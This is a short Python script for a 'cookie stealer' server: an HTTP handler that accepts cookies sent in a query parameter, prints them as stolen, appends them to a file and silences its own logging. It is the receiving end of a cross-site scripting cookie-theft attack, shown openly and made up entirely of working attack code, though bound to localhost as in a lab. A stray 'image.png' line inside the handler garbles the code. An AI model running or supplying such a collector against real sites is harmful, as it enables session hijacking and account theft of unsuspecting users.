from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

class StealHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)

        if 'cookie' in params:
            cookie = params['cookie'][0]
            print(f"\n[STOLEN COOKIE] {cookie}\n")
            with open('stolen_cookies.txt', 'a') as f:
                f.write(f"{cookie}\n")
image.png
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(b'OK')

    def log_message(self, format, *args):
        # Suppress normal logging
        return

if __name__ == '__main__':
    print("Cookie Stealer Server Running on http://127.0.0.1:8000")
    print("Waiting for stolen cookies...\n")
    HTTPServer(('127.0.0.1', 8000), StealHandler).serve_forever()
